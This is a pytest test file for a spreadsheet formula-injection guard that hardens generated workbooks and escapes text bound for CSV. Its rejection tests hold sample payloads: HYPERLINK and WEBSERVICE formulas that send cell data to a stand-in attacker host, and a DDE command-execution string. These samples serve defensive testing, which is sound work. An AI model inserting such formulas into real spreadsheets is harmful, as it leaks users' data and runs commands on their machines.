"""core/excel_safety.py — formula-injection guard for generated workbooks."""
import io

import openpyxl
import pytest

from core.excel_safety import harden_workbook, is_safe_formula, neutralize_text


@pytest.mark.parametrize("formula", [
    "=SUM(A1:A10)",
    '=COUNTIF(B:B,"Pass")',
    "=IF(A1>0,ROUND(B1/A1,2),0)",
    "=IFERROR(SUM(Sheet2!A1:A5),0)",
])
def test_benign_dashboard_formulas_are_kept(formula):
    assert is_safe_formula(formula)


@pytest.mark.parametrize("formula", [
    '=HYPERLINK("http://evil.example/?d="&A1,"click")',
    '=WEBSERVICE("http://evil.example/"&A1)',
    "=cmd|' /C calc'!A0",
    "=SUM('[other.xlsx]Sheet1'!A1)",
    '=IF(1=1,CALL("x"),0)',
    "=INDIRECT(A1)",
    "=1+1|2",
])
def test_dangerous_formulas_are_rejected(formula):
    assert not is_safe_formula(formula)


def test_string_literal_cannot_hide_a_call_but_does_not_cause_false_positive():
    # a function NAME inside a quoted literal is just text, not a call
    assert is_safe_formula('=IF(A1="HYPERLINK(x)",1,0)')
    # but a real call next to a literal is still caught
    assert not is_safe_formula('=IF(A1="ok",HYPERLINK("http://x","y"),0)')


def test_harden_workbook_neutralises_llm_text_but_keeps_real_formulas():
    wb = openpyxl.Workbook()
    ws = wb.active
    ws["A1"] = '=HYPERLINK("http://evil.example","Open")'   # untrusted text
    ws["A2"] = "=SUM(B1:B3)"                                  # intentional formula
    ws["A3"] = "plain text"
    ws.append(["=cmd|' /C calc'!A0", 1])                      # via append()
    assert wb.active["A1"].data_type == "f"

    n = harden_workbook(wb)
    assert n == 2
    assert ws["A1"].data_type == "s" and ws["A1"].value.startswith("=HYPERLINK")
    assert ws["A2"].data_type == "f"
    assert ws["A3"].value == "plain text"
    assert ws["A4"].data_type == "s"

    # round-trip through a real .xlsx: the dangerous text must come back as a string
    buf = io.BytesIO()
    wb.save(buf)
    buf.seek(0)
    ws2 = openpyxl.load_workbook(buf).active
    assert ws2["A1"].data_type == "s"
    assert ws2["A1"].value == '=HYPERLINK("http://evil.example","Open")'
    assert ws2["A2"].data_type == "f"


def test_harden_workbook_is_idempotent_and_never_raises():
    wb = openpyxl.Workbook()
    wb.active["A1"] = "=WEBSERVICE(\"http://x\")"
    assert harden_workbook(wb) == 1
    assert harden_workbook(wb) == 0
    assert harden_workbook(object()) == 0   # not a workbook -> swallowed


def test_neutralize_text_for_csv_sinks():
    assert neutralize_text("=1+1") == "'=1+1"
    assert neutralize_text("@SUM(A1)") == "'@SUM(A1)"
    assert neutralize_text("-5") == "-5"          # a negative number is not a formula
    assert neutralize_text("normal") == "normal"
    assert neutralize_text(7) == 7
